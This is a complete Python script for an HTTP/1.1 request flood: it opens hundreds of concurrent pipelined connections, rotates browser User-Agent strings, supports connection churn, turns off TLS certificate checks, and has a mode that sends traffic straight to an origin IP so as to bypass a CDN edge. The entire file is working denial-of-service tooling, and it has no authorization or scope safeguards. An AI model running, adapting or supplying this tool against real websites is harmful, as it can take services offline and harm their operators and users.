#!/usr/bin/env python3
"""Fast HTTP/1.1 request flood, direct to origin, pipelined.

Blasts complete HTTP requests at the target as fast as the client can
generate them. Raw asyncio sockets, HTTP/1.1 pipelining (multiple
requests per connection before reading), optional connection churn.

Direct-to-origin: --host + --host-header hits an origin IP while
presenting the correct Host header, bypassing a CDN edge.

If the target is behind a CDN, the flood hits the edge, not the origin —
resolve the origin IP first.
"""
import argparse, asyncio, errno, random, signal, ssl, sys, time
from collections import Counter
from urllib.parse import urlparse

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
]


def build_request(host_header, path, connection_close=False):
    conn = "close" if connection_close else "keep-alive"
    return (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        f"User-Agent: {random.choice(UA_POOL)}\r\n"
        f"Accept: */*\r\n"
        f"Connection: {conn}\r\n"
        f"\r\n"
    ).encode()


async def read_response(reader, timeout):
    """Read one HTTP response and drain its body. Return status code or None."""
    try:
        status_line = await asyncio.wait_for(reader.readline(), timeout)
        if not status_line:
            return None
        parts = status_line.split(b" ", 2)
        if len(parts) < 2 or not parts[0].startswith(b"HTTP/"):
            return None
        try:
            status = int(parts[1])
        except ValueError:
            return None

        content_length = None
        chunked = False
        while True:
            line = await asyncio.wait_for(reader.readline(), timeout)
            if line in (b"\r\n", b"\n", b""):
                break
            lower = line.lower()
            if lower.startswith(b"content-length:"):
                try:
                    content_length = int(line.split(b":", 1)[1].strip())
                except ValueError:
                    pass
            elif lower.startswith(b"transfer-encoding:") and b"chunked" in lower:
                chunked = True

        if status in (204, 304) or 100 <= status < 200:
            return status

        if chunked:
            while True:
                size_line = await asyncio.wait_for(reader.readline(), timeout)
                if not size_line:
                    return None
                try:
                    size = int(size_line.strip().split(b";")[0], 16)
                except ValueError:
                    return None
                if size == 0:
                    await asyncio.wait_for(reader.readline(), timeout)
                    break
                await asyncio.wait_for(reader.readexactly(size + 2), timeout)
        elif content_length:
            await asyncio.wait_for(reader.readexactly(content_length), timeout)

        return status
    except (asyncio.TimeoutError, ConnectionError, OSError,
            asyncio.IncompleteReadError, ValueError):
        return None


async def worker(cfg, stats, stop, sem):
    async with sem:
        while not stop.is_set():
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(cfg.host, cfg.port, ssl=cfg.ssl_ctx),
                    cfg.connect_timeout,
                )
            except (OSError, asyncio.TimeoutError) as e:
                key = (errno.errorcode.get(e.errno, type(e).__name__)
                       if isinstance(e, OSError) else type(e).__name__)
                stats.fail[key] += 1
                try:
                    await asyncio.wait_for(stop.wait(), cfg.reconnect_delay)
                except asyncio.TimeoutError:
                    pass
                continue

            req = build_request(cfg.host_header, cfg.path, cfg.connection_close)
            try:
                while not stop.is_set():
                    if cfg.pipeline > 1 and not cfg.connection_close:
                        for _ in range(cfg.pipeline):
                            writer.write(req)
                        await writer.drain()
                        for _ in range(cfg.pipeline):
                            st = await read_response(reader, cfg.response_timeout)
                            if st is None:
                                raise ConnectionError("read failed")
                            stats.responses[st] += 1
                            stats.requests += 1
                    else:
                        writer.write(req)
                        await writer.drain()
                        st = await read_response(reader, cfg.response_timeout)
                        if st is None:
                            raise ConnectionError("read failed")
                        stats.responses[st] += 1
                        stats.requests += 1
                        if cfg.connection_close:
                            break
            except (ConnectionError, OSError, asyncio.TimeoutError):
                stats.reconnects += 1
            finally:
                try:
                    writer.close()
                except (ConnectionError, OSError):
                    pass
                try:
                    await asyncio.wait_for(writer.wait_closed(), timeout=1.0)
                except (asyncio.TimeoutError, ConnectionError, OSError):
                    pass


async def reporter(cfg, stats, stop):
    last_requests = 0
    last_t = time.monotonic()
    while not stop.is_set():
        try:
            await asyncio.wait_for(stop.wait(), cfg.stats_every)
            return
        except asyncio.TimeoutError:
            pass
        now = time.monotonic()
        dt = now - last_t
        rps = (stats.requests - last_requests) / dt if dt > 0 else 0.0
        last_requests = stats.requests
        last_t = now
        print(
            f"req={stats.requests} rps={rps:.0f} resp={sum(stats.responses.values())} "
            f"reconn={stats.reconnects}",
            flush=True,
        )


class Cfg:
    def __init__(self, args):
        self.host = args.host
        self.port = args.port
        self.host_header = args.host_header or args.host
        self.path = args.path
        self.connections = args.connections
        self.pipeline = args.pipeline
        self.connection_close = args.connection_close
        self.connect_timeout = args.connect_timeout
        self.response_timeout = args.response_timeout
        self.reconnect_delay = args.reconnect_delay
        self.max_runtime = args.max_runtime
        self.stats_every = args.stats_every
        self.ssl_ctx = None
        if args.tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            self.ssl_ctx = ctx


class Stats:
    def __init__(self):
        self.requests = 0
        self.responses = Counter()
        self.fail = Counter()
        self.reconnects = 0


def summary(stats, elapsed):
    print("\n=== request flood summary ===")
    print(f"duration: {elapsed:.1f}s")
    print(f"total requests: {stats.requests}")
    if elapsed > 0:
        print(f"overall rps: {stats.requests / elapsed:.0f}")
    print(f"responses received: {sum(stats.responses.values())}")
    if stats.responses:
        breakdown = ", ".join(f"{k}={v}" for k, v in stats.responses.most_common())
        print(f"  by status: {breakdown}")
    if stats.fail:
        breakdown = ", ".join(f"{k}={v}" for k, v in stats.fail.most_common())
        print(f"failed connects: {sum(stats.fail.values())} ({breakdown})")
    print(f"reconnects: {stats.reconnects}")
    if stats.requests > 0 and sum(stats.responses.values()) * 2 < stats.requests:
        print("WARNING: responses << requests — pipelining may not be honored; try --pipeline 1")


def parse_args(argv):
    p = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("--url", help="target URL")
    p.add_argument("--host", help="target IP/host (overrides URL hostname)")
    p.add_argument("--host-header", help="Host header value (defaults to host)")
    p.add_argument("--port", type=int)
    p.add_argument("--path", default="/")
    p.add_argument("--connections", type=int, default=200)
    p.add_argument("--pipeline", type=int, default=16,
                   help="requests per connection per cycle (1 = no pipelining)")
    p.add_argument("--connection-close", action="store_true",
                   help="send Connection: close (one request per connection, churn mode)")
    p.add_argument("--tls", action="store_true")
    p.add_argument("--connect-timeout", type=float, default=5.0)
    p.add_argument("--response-timeout", type=float, default=10.0)
    p.add_argument("--reconnect-delay", type=float, default=0.1)
    p.add_argument("--max-runtime", type=float, default=0.0)
    p.add_argument("--stats-every", type=float, default=2.0)
    return p.parse_args(argv)


def main(argv):
    args = parse_args(argv)
    if args.url and not args.host:
        u = urlparse(args.url)
        args.host = u.hostname
        args.port = args.port or (u.port or (443 if u.scheme == "https" else 80))
        if u.scheme == "https":
            args.tls = True
        if u.path and args.path == "/":
            args.path = u.path
    if not args.host:
        print("error: --url or --host required", file=sys.stderr)
        return 2
    if not args.port:
        args.port = 443 if args.tls else 80

    cfg = Cfg(args)
    stats = Stats()

    async def run():
        stop = asyncio.Event()
        loop = asyncio.get_running_loop()
        for s in (signal.SIGINT, signal.SIGTERM):
            try:
                loop.add_signal_handler(s, stop.set)
            except NotImplementedError:
                pass
        sem = asyncio.Semaphore(cfg.connections)
        workers = [asyncio.create_task(worker(cfg, stats, stop, sem))
                   for _ in range(cfg.connections)]
        rep = asyncio.create_task(reporter(cfg, stats, stop))
        t0 = time.monotonic()
        tasks = workers + [rep]
        while not stop.is_set():
            await asyncio.sleep(0.2)
            if cfg.max_runtime > 0 and time.monotonic() - t0 >= cfg.max_runtime:
                stop.set()
                break
        done, pending = await asyncio.wait(tasks, timeout=5.0)
        for t in pending:
            t.cancel()
        await asyncio.gather(*pending, return_exceptions=True)
        summary(stats, time.monotonic() - t0)

    asyncio.run(run())
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))